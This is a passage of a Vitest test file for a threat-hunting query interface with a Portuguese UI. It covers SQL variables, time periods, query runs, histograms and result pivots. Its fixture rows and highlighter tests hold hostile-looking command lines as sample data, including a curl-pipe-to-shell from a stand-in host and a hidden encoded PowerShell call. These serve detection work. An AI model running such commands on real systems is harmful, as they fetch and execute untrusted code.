import { fireEvent, screen, waitFor, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { EditorView } from '@codemirror/view';
import { beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import type { HuntLibrary, HuntQuery, HuntRun } from '../../api/hunt';
import { apiError, installFetch, json, sessionRoutes, type Route } from '../../test/mockFetch';
import { renderApp } from '../../test/render';
import { PERIOD_PRESETS, aroundInstant, inputToIso, isoToInput, periodFromParams, periodProblem, resolvePeriod } from './period';
import { builtinQuery, scanVariables, syncVariables, validateValue, toRunVariables, newVariable } from './model';
import { applyFilters, defang, resultFiltersFromParams, highlightCmd, smartTruncate, valueKind } from './values';
import { bucketize } from './TimeHistogram';
import { huntConfig } from './useHuntRun';

const SLOW = { timeout: 15_000 };
vi.setConfig({ testTimeout: 30_000 });

beforeAll(() => {
  // CodeMirror measures text with ranges, which jsdom does not implement.
  const rect = { x: 0, y: 0, top: 0, left: 0, right: 0, bottom: 0, width: 0, height: 0, toJSON: () => ({}) };
  Range.prototype.getBoundingClientRect = () => rect as DOMRect;
  Range.prototype.getClientRects = () => ({ length: 0, item: () => null, [Symbol.iterator]: function* () {} }) as unknown as DOMRectList;
});

beforeEach(() => {
  huntConfig.pollMs = 20;
});

const PROCESS_SQL = "SELECT time, device_id, device_name, process_name, process_path, process_command_line, process_guid, dst_ip\nFROM process\nWHERE device_name LIKE '%$$Device$$%'";

const datalakeQuery: HuntQuery = {
  ref: 'system:dl_process_generic_linux',
  source: 'datalake',
  os: ['linux'],
  category: 'process',
  title: 'Busca genérica de processos (Linux)',
  description: 'Processos por dispositivo, usuário e linha de comando.',
  mitre: ['T1059'],
  sql: PROCESS_SQL,
  variables: [{ name: 'Device', label: 'Nome do dispositivo', type: 'string', default: '%', required: false }],
  default_range: '24h',
  owner: null,
  visibility: 'system',
  editable: false,
};

const liveQuery: HuntQuery = {
  ref: 'hunt:process_by_sha256',
  source: 'live',
  os: ['linux', 'windows'],
  category: 'process',
  title: 'Processos por SHA-256',
  description: 'Quem executa este binário agora.',
  mitre: [],
  sql: 'SELECT pid, name FROM processes WHERE sha256 = $$sha256$$',
  variables: [{ name: 'sha256', label: 'SHA-256', type: 'sha256', default: '', required: true }],
  default_range: '24h',
  owner: null,
  visibility: 'system',
  editable: false,
};

const LIBRARY: HuntLibrary = {
  categories: [
    { id: 'process', title: 'Processos', description: 'O que executou.', icon: 'process', count: { datalake: 1, live: 1 } },
    { id: 'dns', title: 'DNS', description: 'Consultas de nomes.', icon: 'dns', count: { datalake: 0, live: 3 } },
    { id: 'file', title: 'Arquivos', description: 'O que foi tocado.', icon: 'file', count: { datalake: 2, live: 0 } },
  ],
  queries: [datalakeQuery, liveQuery],
};

const SCHEMA = {
  dialect: 'clickhouse',
  views: [
    {
      name: 'process',
      description: 'Processos',
      columns: [
        { name: 'time', type: 'DateTime64(3)', description: 'Quando' },
        { name: 'process_path', type: 'String', description: 'Caminho', example: '/usr/bin/curl' },
      ],
    },
  ],
  functions_hint: ['groupArray', 'countIf'],
  limits: { max_rows: 10000, max_window_days: 31, timeout_s: 30, max_sql_bytes: 32768 },
};

const COLUMNS = [
  { name: 'time', type: 'DateTime64(3)' },
  { name: 'device_id', type: 'String' },
  { name: 'device_name', type: 'String' },
  { name: 'process_name', type: 'String' },
  { name: 'process_path', type: 'String' },
  { name: 'process_command_line', type: 'String' },
  { name: 'process_guid', type: 'String' },
  { name: 'dst_ip', type: 'String' },
];

const GUID = '0f0e0d0c-0b0a-4908-8706-050403020100';
const CMD = 'powershell -nop -w hidden -enc SQBFAFgA';
const ROWS: unknown[][] = [
  ['2026-11-30 10:00:00.000', 'd1', 'web-01', 'curl', '/usr/bin/curl', 'curl http://x.test/a | sh', GUID, '203.0.113.7'],
  ['2026-11-30 10:30:00.000', 'd1', 'web-01', 'pwsh', '/usr/bin/pwsh', CMD, GUID, '203.0.113.8'],
  ['2026-11-30 11:15:00.000', 'd2', 'db-02', 'bash', '/usr/bin/bash', 'bash -c true', GUID, ''],
];

function runBody(over: Partial<HuntRun> = {}): HuntRun {
  return {
    id: 'run-1',
    status: 'done',
    progress: { read_rows: 1_400_000, read_bytes: 1, elapsed_ms: 2100 },
    columns: COLUMNS,
    rows: ROWS,
    row_count: ROWS.length,
    truncated: false,
    error: null,
    from: '2026-11-30T10:00:00.000Z',
    to: '2026-11-30T12:00:00.000Z',
    time_column: 'time',
    ...over,
  };
}

function base(extra: Route[] = []): Route[] {
  return [
    ...sessionRoutes('analyst'),
    // The test's own routes first: the first match wins.
    ...extra,
    ['GET', '/api/hunt/library', () => json(200, LIBRARY)],
    ['GET', '/api/hunt/schema', () => json(200, SCHEMA)],
    ['POST', '/api/hunt/validate', () => json(200, { ok: true, variables_found: ['Device'], views: ['process'] })],
    ['GET', '/api/live-discover/schema', () => json(200, { format: '1', agent_commit: 'x', functions: [], limits: {}, groups: [], tables: [] })],
    ['GET', '/api/live-discover/device-facets', () => json(200, { groups: [], tags: [] })],
    ['GET', '/api/devices', () => json(200, { items: [], total: 0 })],
  ];
}

const QUERY_URL = `/investigation/queries/query/${encodeURIComponent(datalakeQuery.ref)}`;

// ------------------------------------------------------------------ pure model

describe('Consultas: modelo', () => {
  it('detects $$Nome$$ variables (spaces, signs, inside literals), skipping comments', () => {
    const sql = "SELECT 1 -- $$Comentado$$\nWHERE a LIKE '%$$Command Line$$%' AND n < $$Ignore when > N Duplicates$$ /* $$Outro$$ */ AND b = $$Command Line$$";
    expect(scanVariables(sql)).toEqual(['Command Line', 'Ignore when > N Duplicates']);
  });

  it('keeps what the analyst filled in while the rows follow the SQL', () => {
    const first = syncVariables('SELECT $$Device$$, $$Port$$', []);
    expect(first.map((v) => [v.name, v.type, v.default])).toEqual([
      ['Device', 'string', '%'],
      ['Port', 'int', ''],
    ]);
    const edited = first.map((v) => (v.name === 'Device' ? { ...v, label: 'Dispositivo', required: true } : v));
    const next = syncVariables('SELECT $$Port$$, $$Device$$, $$IP$$', edited);
    expect(next.map((v) => v.name)).toEqual(['Port', 'Device', 'IP']);
    expect(next[1]).toMatchObject({ label: 'Dispositivo', required: true });
    expect(next[2].type).toBe('ip');
    expect(syncVariables('SELECT 1', next)).toEqual([]);
  });

  it('validates typed values and builds the run variables (lists as arrays)', () => {
    const v = (type: string, required = false) => ({ ...newVariable('X'), type, required });
    expect(validateValue(v('int'), 'abc')).toMatch(/inteiro/);
    expect(validateValue(v('int'), '12')).toBeNull();
    expect(validateValue(v('sha256'), 'zz')).toMatch(/SHA-256/);
    expect(validateValue(v('ip'), '10.0.0.1')).toBeNull();
    expect(validateValue(v('string', true), ' ')).toBe('Obrigatório.');
    expect(toRunVariables([{ ...newVariable('L'), type: 'list_string' }, newVariable('S')], { L: 'a, b\nc', S: 'x%' })).toEqual([
      { name: 'L', type: 'list_string', value: ['a', 'b', 'c'] },
      { name: 'S', type: 'string', value: 'x%' },
    ]);
  });

  it('reads and writes the period in either zone, with a 31-day limit', () => {
    expect(PERIOD_PRESETS.map((p) => p.label)).toEqual(['15 min', '1 h', '24 h', '7 d', '30 d']);
    const iso = '2026-11-30T14:05:00.000Z';
    expect(isoToInput(iso, 'utc')).toBe('2026-11-30 14:05');
    expect(inputToIso('2026-11-30 14:05', 'utc')).toBe(iso);
    expect(inputToIso('2026-13-40 99:99', 'utc')).toBeUndefined();
    const local = inputToIso('2026-11-30 14:05', 'local') as string;
    expect(isoToInput(local, 'local')).toBe('2026-11-30 14:05');
    expect(periodFromParams(new URLSearchParams('range=7d'))).toEqual({ preset: '7d' });
    expect(periodFromParams(new URLSearchParams('range=bogus'))).toEqual({ preset: '24h' });
    const now = Date.parse(iso);
    expect(resolvePeriod({ preset: '1h' }, now)).toEqual({ from: '2026-11-30T13:05:00.000Z', to: iso });
    expect(periodProblem({ preset: 'custom', from: '2026-10-01T00:00:00Z', to: '2026-12-01T00:00:00Z' })).toMatch(/31 dias/);
    expect(periodProblem({ preset: 'custom', from: iso, to: iso })).toMatch(/depois/);
    expect(aroundInstant('2026-11-30 10:00:00.000'.replace(' ', 'T') + 'Z')).toEqual({
      preset: 'custom',
      from: '2026-11-30T09:55:00.000Z',
      to: '2026-11-30T10:05:00.000Z',
    });
  });

  it('marks the suspicious pieces of a command line and keeps them when it is cut', () => {
    const segs = highlightCmd(CMD);
    expect(segs.filter((s) => s.flag).map((s) => s.text)).toEqual(['-nop', '-w hidden', '-enc']);
    expect(highlightCmd('curl http://x | sh').find((s) => s.flag)?.text).toBe('curl http://x | sh');
    expect(highlightCmd('echo aGk= | base64 -d').some((s) => s.flag)).toBe(true);
    expect(highlightCmd('ls -la /tmp').some((s) => s.flag)).toBe(false);
    const long = `/usr/bin/python3 ${'a'.repeat(300)} -enc ${'b'.repeat(200)}`;
    const cut = smartTruncate(long);
    expect(cut.map((s) => s.text).join('').length).toBeLessThan(long.length / 2);
    expect(cut.some((s) => s.flag === 'comando codificado')).toBe(true);
    expect(smartTruncate('ls -la')).toEqual([{ text: 'ls -la' }]);
  });

  it('defangs, classifies values and filters rows by "=" and "!="', () => {
    expect(defang('1.2.3.4')).toBe('1[.]2[.]3[.]4');
    expect(defang('https://evil.example.com/a')).toBe('hxxps://evil[.]example[.]com/a');
    expect(valueKind('x', 'String', 'a'.repeat(64))).toBe('sha256');
    expect(valueKind('src_ip', 'String', '')).toBe('ip');
    expect(valueKind('process_command_line', 'String', 'ls')).toBe('cmdline');
    const filters = resultFiltersFromParams(new URLSearchParams([['pf', 'device_name~eq~web-01'], ['pf', 'process_name~neq~curl']]));
    expect(filters).toEqual([
      { column: 'device_name', op: 'eq', value: 'web-01' },
      { column: 'process_name', op: 'neq', value: 'curl' },
    ]);
    expect(applyFilters(ROWS, COLUMNS, filters, '').map((r) => r.index)).toEqual([1]);
    expect(applyFilters(ROWS, COLUMNS, [], 'db-02').map((r) => r.index)).toEqual([2]);
  });

  it('buckets times over the window and offers a fleet prevalence per kind of value', () => {
    const from = Date.parse('2026-11-30T10:00:00Z');
    const to = Date.parse('2026-11-30T12:00:00Z');
    const b = bucketize([from, from + 1000, to - 1000], from, to, 4);
    expect(b.map((x) => x.count)).toEqual([2, 0, 0, 1]);
    expect(builtinQuery('builtin:prevalence_sha256')?.sql).toContain('process_sha256 = $$SHA-256$$');
    expect(builtinQuery('builtin:prevalence_nope')).toBeNull();
  });
});

// ------------------------------------------------------------------ catalogue and redirects

describe('Consultas: biblioteca', () => {
  it('shows the categories as a grid with counts and filters by source (asking the server)', async () => {
    const user = userEvent.setup();
    const mock = installFetch(base());
    renderApp('/investigation/queries');
    const grid = await screen.findByRole('list', { name: 'Categorias' }, SLOW);
    expect(within(grid).getByRole('link', { name: /Processos 2 consultas · 1 data lake · 1 ao vivo O que executou/ })).toBeInTheDocument();
    expect(within(grid).getByRole('link', { name: /DNS 3 consultas/ })).toBeInTheDocument();
    expect(mock.to('GET', '/api/hunt/library')[0].query.get('source')).toBe('all');

    await user.click(screen.getByRole('radio', { name: 'Ao vivo (endpoints online)' }));
    await waitFor(() => expect(mock.to('GET', '/api/hunt/library').at(-1)!.query.get('source')).toBe('live'));
    // Only the categories with live queries remain, with the live count.
    await waitFor(() => expect(within(screen.getByRole('list', { name: 'Categorias' })).queryByRole('link', { name: /Arquivos/ })).not.toBeInTheDocument());
    expect(within(screen.getByRole('list', { name: 'Categorias' })).getByRole('link', { name: /Processos 1 consulta O que/ })).toBeInTheDocument();
  });

  it('opens a category as a list with source, system and MITRE, and links to the query page', async () => {
    const user = userEvent.setup();
    installFetch(base());
    const { router } = renderApp('/investigation/queries');
    await user.click(await screen.findByRole('link', { name: /Processos 2 consultas/ }, SLOW));
    expect(router.state.location.search).toBe('?cat=process');
    const table = await screen.findByRole('table', { name: 'Consultas' });
    expect(within(table).getByTitle('Command and Scripting Interpreter')).toHaveTextContent('T1059');
    expect(within(table).getByText('Data lake (histórico)')).toBeInTheDocument();
    expect(within(table).getByRole('link', { name: 'Processos por SHA-256' })).toHaveAttribute('href', '/investigation/queries/query/hunt%3Aprocess_by_sha256');
    expect(within(table).getAllByText('Linux').length).toBeGreaterThan(0);
  });

  it('redirects the old addresses keeping their parameters', async () => {
    installFetch(base());
    const live = renderApp('/investigation/live-discover/query/hunt%3Aprocess_by_sha256?v.sha256=abc&os=linux');
    await waitFor(() => expect(decodeURIComponent(live.router.state.location.pathname)).toBe('/investigation/queries/query/hunt:process_by_sha256'), SLOW);
    expect(live.router.state.location.search).toBe('?v.sha256=abc&os=linux');
    live.unmount();

    const lake = renderApp('/investigation/data-lake');
    await waitFor(() => expect(lake.router.state.location.pathname).toBe('/investigation/queries'), SLOW);
    expect(lake.router.state.location.search).toBe('?source=datalake');
    lake.unmount();

    const catalog = renderApp('/investigation/data-lake?catalog=net_connections_to_ip&v.ip=203.0.113.7');
    await waitFor(() => expect(catalog.router.state.location.pathname).toBe('/investigation'), SLOW);
    expect(catalog.router.state.location.search).toBe('?catalog=net_connections_to_ip&v.ip=203.0.113.7');
    catalog.unmount();

    const entry = renderApp('/investigation/live-discover');
    await waitFor(() => expect(entry.router.state.location.pathname).toBe('/investigation/queries'), SLOW);
    expect(entry.router.state.location.search).toBe('?source=live');
  });
});

// ------------------------------------------------------------------ designer and editor

function editorView(): EditorView {
  const dom = document.querySelector('.cm-editor') as HTMLElement;
  return EditorView.findFromDOM(dom) as EditorView;
}

describe('Consultas: designer e editor SQL', () => {
  it('detects $$…$$ in the SQL and keeps the variable table in sync', async () => {
    installFetch(base());
    renderApp('/investigation/queries/new');
    await screen.findByLabelText('SQL da consulta', undefined, SLOW);
    expect(screen.getAllByText(/para criar uma variável/)[0]).toBeInTheDocument();
    const view = editorView();
    view.dispatch({ changes: { from: 0, to: view.state.doc.length, insert: "SELECT * FROM process WHERE device_name LIKE '%$$Device$$%' AND process_name = $$Process Name$$" } });
    const table = await screen.findByRole('table', { name: 'Variáveis da consulta' });
    expect(within(table).getByText('$$Device$$')).toBeInTheDocument();
    expect(within(table).getByText('$$Process Name$$')).toBeInTheDocument();
    expect(within(table).getByLabelText('Valor padrão de Device')).toHaveValue('%');
    // the form of values (execution) follows the same rows
    expect(screen.getByLabelText('Valor para testar de Process Name')).toBeInTheDocument();
    // a placeholder that leaves the SQL takes its row away
    view.dispatch({ changes: { from: 0, to: view.state.doc.length, insert: 'SELECT 1' } });
    await waitFor(() => expect(screen.queryByRole('table', { name: 'Variáveis da consulta' })).not.toBeInTheDocument());
  });

  it('underlines the validation error where it is, without touching the text', async () => {
    const sql = 'SELECT 1\nFROM process\nSETTINGS max_threads = 1';
    const mock = installFetch(
      base([
        [
          'POST',
          '/api/hunt/validate',
          () => json(422, { error: { code: 'sql_invalid', message: 'SETTINGS não é permitido', detail: { line: 3, column: 1, token: 'SETTINGS' } } }),
        ],
      ]),
    );
    renderApp('/investigation/queries/new');
    await screen.findByLabelText('SQL da consulta', undefined, SLOW);
    const view = editorView();
    view.dispatch({ changes: { from: 0, to: 0, insert: sql } });
    expect(await screen.findByText('Linha 3, coluna 1: SETTINGS não é permitido', undefined, SLOW)).toBeInTheDocument();
    expect(mock.to('POST', '/api/hunt/validate').at(-1)!.body).toMatchObject({ sql });
    expect(editorView().state.doc.toString()).toBe(sql);
    await waitFor(() => expect(document.querySelector('.cm-lintRange-error')).not.toBeNull());
    expect(document.querySelector('.cm-lintRange-error')?.textContent).toBe('SETTINGS');
    // the run waits for the fix
    expect(screen.getByRole('button', { name: 'Executar' })).toHaveAttribute('aria-disabled', 'true');
  });

  it('opens the schema in a drawer with search and inserts a name at the cursor', async () => {
    const user = userEvent.setup();
    installFetch(base());
    renderApp('/investigation/queries/new');
    await screen.findByLabelText('SQL da consulta', undefined, SLOW);
    await user.click(screen.getByRole('button', { name: 'Esquema' }));
    const drawer = await screen.findByRole('complementary', { name: /Views e colunas/ });
    await user.type(within(drawer).getByRole('searchbox', { name: 'Buscar no esquema' }), 'caminho');
    expect(within(drawer).queryByText('time')).not.toBeInTheDocument();
    await user.click(await within(drawer).findByRole('button', { name: 'process_path' }));
    await waitFor(() => expect(editorView().state.doc.toString()).toBe('process_path'));
  });
});

// ------------------------------------------------------------------ execution and results

describe('Consultas: execução no data lake', () => {
  it('runs asynchronously with progress, cancels, and keeps the state in the URL', async () => {
    const user = userEvent.setup();
    let polls = 0;
    const mock = installFetch(
      base([
        ['POST', '/api/hunt/runs', () => json(202, { id: 'run-1', status: 'running' })],
        [
          'GET',
          '/api/hunt/runs/run-1',
          () => {
            polls += 1;
            return json(200, polls > 3 && mockCancelled() ? runBody({ status: 'cancelled', rows: [], row_count: 0 }) : runBody({ status: 'running', rows: [], row_count: 0 }));
          },
        ],
        ['DELETE', '/api/hunt/runs/run-1', () => json(200, { status: 'cancelled' })],
      ]),
    );
    function mockCancelled() {
      return mock.to('DELETE', '/api/hunt/runs/run-1').length > 0;
    }
    const { router } = renderApp(`${QUERY_URL}?v.Device=web-%25&range=7d&tz=local`);
    expect(await screen.findByLabelText('Nome do dispositivo', undefined, SLOW)).toHaveValue('web-%');
    await user.click(screen.getByRole('button', { name: 'Executar' }));

    expect(await screen.findByText(/1,4 M eventos lidos · .* · 2,1 s/)).toBeInTheDocument();
    const body = mock.to('POST', '/api/hunt/runs')[0].body as Record<string, unknown>;
    expect(body).toMatchObject({ variables: [{ name: 'Device', type: 'string', value: 'web-%' }], query_ref: datalakeQuery.ref, limit: 1000 });
    const span = Date.parse(body.to as string) - Date.parse(body.from as string);
    expect(span).toBe(7 * 86_400_000);
    expect(router.state.location.search).toContain('run=run-1');
    expect(router.state.location.search).toContain('v.Device=web-%25');
    expect(router.state.location.search).toContain('range=7d');
    expect(router.state.location.search).toContain('tz=local');

    await user.click(screen.getAllByRole('button', { name: 'Cancelar' })[0]);
    await waitFor(() => expect(mock.to('DELETE', '/api/hunt/runs/run-1')).toHaveLength(1));
    expect((await screen.findAllByText(/Consulta cancelada/)).length).toBeGreaterThan(0);
  });

  it('shows too_many_runs in Portuguese and does not touch the form', async () => {
    const user = userEvent.setup();
    installFetch(base([['POST', '/api/hunt/runs', () => apiError(429, 'too_many_runs', 'x')]]));
    renderApp(QUERY_URL);
    await user.click(await screen.findByRole('button', { name: 'Executar' }, SLOW));
    expect(await screen.findByText(/3 execuções em andamento/)).toBeInTheDocument();
  });

  it('draws the histogram of time_column; a bar re-runs the query on its interval', async () => {
    const user = userEvent.setup();
    const mock = installFetch(
      base([
        ['POST', '/api/hunt/runs', () => json(202, { id: 'run-2', status: 'running' })],
        ['GET', '/api/hunt/runs/run-1', () => json(200, runBody())],
        ['GET', '/api/hunt/runs/run-2', () => json(200, runBody({ id: 'run-2', rows: [ROWS[0]], row_count: 1 }))],
      ]),
    );
    const { router } = renderApp(`${QUERY_URL}?range=custom&from=2026-11-30T10:00:00.000Z&to=2026-11-30T12:00:00.000Z&run=run-1`);
    const hist = await screen.findByRole('group', { name: /Eventos por período, 3 no total/ }, SLOW);
    const bars = within(hist).getAllByRole('button');
    expect(bars).toHaveLength(3);
    // 48 buckets over 2 h: 2 min 30 s each; the 10:00 row is bucket 0.
    expect(bars[0]).toHaveAccessibleName(/2026-11-30 10:00:00 a 2026-11-30 10:02:30: 1 eventos/);
    // A click filters the rows already loaded (the chip says so); the server is asked only on "Refazer a consulta".
    await user.click(bars[0]);
    expect(await screen.findByRole('button', { name: /Remover o zoom/ })).toBeInTheDocument();
    expect(mock.to('POST', '/api/hunt/runs')).toHaveLength(0);
    await user.click(screen.getByRole('button', { name: 'Refazer a consulta neste intervalo' }));
    await waitFor(() => expect(mock.to('POST', '/api/hunt/runs')).toHaveLength(1));
    const body = mock.to('POST', '/api/hunt/runs')[0].body as Record<string, string>;
    expect(body.from).toBe('2026-11-30T10:00:00.000Z');
    expect(body.to).toBe('2026-11-30T10:02:30.000Z');
    await waitFor(() => expect(router.state.location.search).toContain('run=run-2'));
    expect(router.state.location.search).toContain('range=custom');
  });

  it('drags across bars to take a longer interval (and shows the same in the period fields)', async () => {
    installFetch(
      base([
        ['POST', '/api/hunt/runs', () => json(202, { id: 'run-2', status: 'running' })],
        ['GET', '/api/hunt/runs/run-1', () => json(200, runBody())],
        ['GET', '/api/hunt/runs/run-2', () => json(200, runBody({ id: 'run-2', rows: [], row_count: 0 }))],
      ]),
    );
    const { router } = renderApp(`${QUERY_URL}?range=custom&from=2026-11-30T10:00:00.000Z&to=2026-11-30T12:00:00.000Z&run=run-1`);
    const hist = await screen.findByRole('group', { name: /Eventos por período/ }, SLOW);
    const bars = within(hist).getAllByRole('button');
    fireEvent.pointerDown(bars[0]);
    fireEvent.pointerEnter(bars[2]);
    fireEvent.pointerUp(window);
    await waitFor(() => expect(router.state.location.search).toContain('run=run-2'));
    const params = new URLSearchParams(router.state.location.search);
    expect(params.get('from')).toBe('2026-11-30T10:00:00.000Z');
    expect(params.get('to')).toBe('2026-11-30T11:17:30.000Z');
    expect(screen.getByLabelText('De (UTC)')).toHaveValue('2026-11-30 10:00');
  });
});

describe('Consultas: resultados e pivô', () => {
  async function openResults(extra: Route[] = [], more = "") {
    const mock = installFetch(base([['GET', '/api/hunt/runs/run-1', () => json(200, runBody())], ...extra]));
    const view = renderApp(`${QUERY_URL}?range=custom&from=2026-11-30T10:00:00.000Z&to=2026-11-30T12:00:00.000Z&run=run-1${more}`);
    const table = await screen.findByRole('table', { name: 'Resultado da consulta' }, SLOW);
    return { mock, table, ...view };
  }

  it('lists the rows in UTC with the suspicious command-line pieces marked and a drawer per row', async () => {
    const user = userEvent.setup();
    const { table, router } = await openResults();
    expect(within(table).getByText('2026-11-30 10:00:00.000')).toBeInTheDocument();
    expect(within(table).getAllByText(/\[sinal:/).length).toBeGreaterThan(0);
    expect(within(table).getByText('3 sinais')).toBeInTheDocument();

    await user.click(within(table).getByRole('button', { name: 'Abrir os detalhes da linha 2' }));
    const drawer = await screen.findByRole('complementary', { name: 'pwsh' });
    expect(router.state.location.search).toContain('row=1');
    expect(within(drawer).getByText('Linha 2 de 3')).toBeInTheDocument();
    expect(within(drawer).getByLabelText('Linha de comando completa')).toHaveTextContent(/powershell.*-nop.*-w hidden.*-enc SQBFAFgA/);
    expect(within(drawer).getAllByText('process_guid').length).toBe(1);
    await user.click(within(drawer).getByRole('button', { name: 'Próxima' }));
    expect(router.state.location.search).toContain('row=2');
    await user.keyboard('{Escape}');
    await waitFor(() => expect(screen.queryByRole('complementary', { name: 'pwsh' })).not.toBeInTheDocument());
    expect(router.state.location.search).not.toContain('row=');
  });

  it('pivots on a value: filter =, exclude !=, defanged copy, prevalence and process tree', async () => {
    const user = userEvent.setup();
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.defineProperty(navigator, 'clipboard', { value: { writeText }, configurable: true });
    const { table, router } = await openResults([], "&cp=all");

    await user.click(within(table).getAllByRole('button', { name: /203\.0\.113\.7/ })[0]);
    const menu = await screen.findByRole('menu', { name: 'Pivô sobre 203.0.113.7' });
    expect(within(menu).getByRole('menuitem', { name: /Filtrar =/ })).toBeInTheDocument();
    expect(within(menu).getByRole('menuitem', { name: 'Prevalência na frota' })).toHaveAttribute(
      'href',
      '/investigation/queries/query/builtin%3Aprevalence_ip?v.IP=203.0.113.7&range=30d&autorun=1',
    );
    expect(within(menu).getByRole('menuitem', { name: 'Ver eventos com este valor' })).toHaveAttribute('href', '/investigation?tab=ioc&type=ip&value=203.0.113.7');
    await user.click(within(menu).getByRole('menuitem', { name: 'Copiar defanged' }));
    expect(writeText).toHaveBeenCalledWith('203[.]0[.]113[.]7');

    await user.click(within(table).getAllByRole('button', { name: /203\.0\.113\.7/ })[0]);
    await user.click(within(await screen.findByRole('menu')).getByRole('menuitem', { name: /Filtrar =/ }));
    expect(router.state.location.search).toContain('pf=dst_ip%7Eeq%7E203.0.113.7');
    expect(screen.getByRole('button', { name: 'Remover o filtro dst_ip = 203.0.113.7' })).toBeInTheDocument();
    expect(await screen.findByText('1 de 3 linhas')).toBeInTheDocument();

    await user.click(screen.getByRole('button', { name: 'Remover o filtro dst_ip = 203.0.113.7' }));
    expect(screen.getByText('3 linhas')).toBeInTheDocument();
    await user.click(within(table).getAllByRole('button', { name: /curl: pivô/ })[0]);
    await user.click(within(await screen.findByRole('menu')).getByRole('menuitem', { name: /Excluir !=/ }));
    expect(screen.getByText('2 de 3 linhas')).toBeInTheDocument();

    // the guid opens the device's process tree (the row knows the device)
    await user.click(within(table).getAllByRole('button', { name: new RegExp(GUID) })[0]);
    expect(await screen.findByRole('menuitem', { name: 'Abrir árvore do processo' })).toHaveAttribute(
      'href',
      expect.stringContaining(`/devices/d1?tab=processes&guid=${GUID}`),
    );
  });

  it('closes the pivot menu with Esc without closing the drawer behind it', async () => {
    const user = userEvent.setup();
    const { table } = await openResults();
    await user.click(within(table).getByRole('button', { name: 'Abrir os detalhes da linha 1' }));
    const drawer = await screen.findByRole('complementary', { name: 'curl' });
    await user.click(within(drawer).getAllByRole('button', { name: /203\.0\.113\.7/ })[0]);
    expect(await screen.findByRole('menu')).toBeInTheDocument();
    await user.keyboard('{Escape}');
    expect(screen.queryByRole('menu')).not.toBeInTheDocument();
    expect(screen.getByRole('complementary', { name: 'curl' })).toBeInTheDocument();
  });

  it('"±5 min ao redor deste evento" re-runs on the window around the row time', async () => {
    const user = userEvent.setup();
    const { mock, table } = await openResults([['POST', '/api/hunt/runs', () => json(202, { id: 'run-3', status: 'running' })]]);
    await user.click(within(table).getByRole('button', { name: 'Abrir os detalhes da linha 2' }));
    await user.click(await screen.findByRole('button', { name: '±5 min ao redor deste evento' }));
    await waitFor(() => expect(mock.to('POST', '/api/hunt/runs')).toHaveLength(1));
    const body = mock.to('POST', '/api/hunt/runs')[0].body as Record<string, string>;
    expect([body.from, body.to]).toEqual(['2026-11-30T10:25:00.000Z', '2026-11-30T10:35:00.000Z']);
  });

  it('filters quickly, switches the column set and density, and exports the CSV', async () => {
    const user = userEvent.setup();
    const { table, mock } = await openResults([['GET', '/api/hunt/runs/run-1/export.csv', () => new Response('a,b', { status: 200, headers: { 'content-type': 'text/csv' } })]]);
    expect(within(table).queryByRole('columnheader', { name: 'device_id' })).not.toBeInTheDocument();
    await user.selectOptions(screen.getByRole('combobox', { name: 'Conjunto de colunas' }), 'Todas as colunas');
    expect(await within(table).findByRole('columnheader', { name: 'device_id' })).toBeInTheDocument();
    await user.type(screen.getByRole('searchbox', { name: 'Filtro rápido' }), 'db-02');
    expect(await screen.findByText('1 de 3 linhas')).toBeInTheDocument();
    await user.click(screen.getByRole('radio', { name: 'Confortável' }));
    expect(document.querySelector('.q-d-comfortable')).not.toBeNull();
    URL.createObjectURL = vi.fn(() => 'blob:x');
    URL.revokeObjectURL = vi.fn();
    await user.click(screen.getByRole('button', { name: /Exportar CSV/ }));
    await waitFor(() => expect(mock.to('GET', '/api/hunt/runs/run-1/export.csv')).toHaveLength(1));
  });

  it('virtualizes a large result (only a window of rows in the DOM)', async () => {
    const many = Array.from({ length: 2000 }, (_, i) => [`2026-11-30 10:${String(i % 60).padStart(2, '0')}:00.000`, 'd1', 'web-01', `p${i}`, `/bin/p${i}`, 'x', GUID, '']);
    installFetch(base([['GET', '/api/hunt/runs/run-1', () => json(200, runBody({ rows: many, row_count: many.length }))]]));
    renderApp(`${QUERY_URL}?run=run-1`);
    const table = await screen.findByRole('table', { name: 'Resultado da consulta' }, SLOW);
    expect(within(table).getAllByRole('row').length).toBeLessThan(200);
    expect(screen.getByText('2.000 linhas')).toBeInTheDocument();
  });

  it('loads every page of a long result', async () => {
    huntConfig.pageSize = 2;
    try {
      const mock = installFetch(
        base([
          [
            'GET',
            '/api/hunt/runs/run-1',
            (call) => {
              const offset = Number(call.query.get('offset'));
              return json(200, runBody({ rows: ROWS.slice(offset, offset + 2) }));
            },
          ],
        ]),
      );
      renderApp(`${QUERY_URL}?run=run-1`);
      await screen.findByText('3 linhas', undefined, SLOW);
      expect(mock.to('GET', '/api/hunt/runs/run-1').map((c) => c.query.get('offset'))).toEqual(['0', '2']);
    } finally {
      huntConfig.pageSize = 1000;
    }
  });
});

describe('Consultas: ao vivo', () => {
  it('runs a live query on the chosen devices through the Live Discover endpoint', async () => {
    const user = userEvent.setup();
    const sha = 'a'.repeat(64);
    const mock = installFetch(
      base([
        [
          'GET',
          '/api/devices',
          () => json(200, { items: [{ id: 'd1', hostname: 'web-01', online: true, state: 'active', group: null, tags: null, os_name: 'Ubuntu' }], total: 1 }),
        ],
        [
          'POST',
          '/api/live-discover/targets/preview',
          () => json(200, { matched: 1, eligible: 1, offline: 0, inactive: 0, too_many: false, max: 500, devices: [{ id: 'd1', hostname: 'web-01', online: true, group: null, tags: null }] }),
        ],
        [
          'POST',
          '/api/live-discover/runs',
          () =>
            json(201, {
              run: { id: 'lr1', name: 'x', query_ref: null, sql: '', reason: '', target: {}, online_only: true, device_count: 1, created_by: null, created_at: '2026-11-30T10:00:00Z', state: 'running', counts: { pending: 1, running: 0, succeeded: 0, failed: 0, rejected: 0, expired: 0, cancelled: 0 } },
              skipped: [],
            }),
        ],
        ['GET', '/api/live-discover/runs/lr1', () => apiError(500, 'x')],
      ]),
    );
    const { router } = renderApp(`/investigation/queries/query/${encodeURIComponent(liveQuery.ref)}?v.sha256=${sha}`);
    expect(await screen.findByLabelText('SHA-256', undefined, SLOW)).toHaveValue(sha);
    // no period for live: the devices instead
    expect(screen.queryByRole('radio', { name: '24 h' })).not.toBeInTheDocument();
    await user.click(await screen.findByRole('checkbox', { name: /web-01/ }));
    // The button names the reach once the preview is in.
    await user.click(await screen.findByRole('button', { name: 'Executar em 1 dispositivo' }));
    await waitFor(() => expect(mock.to('POST', '/api/live-discover/runs')).toHaveLength(1));
    expect(mock.to('POST', '/api/live-discover/runs')[0].body).toMatchObject({
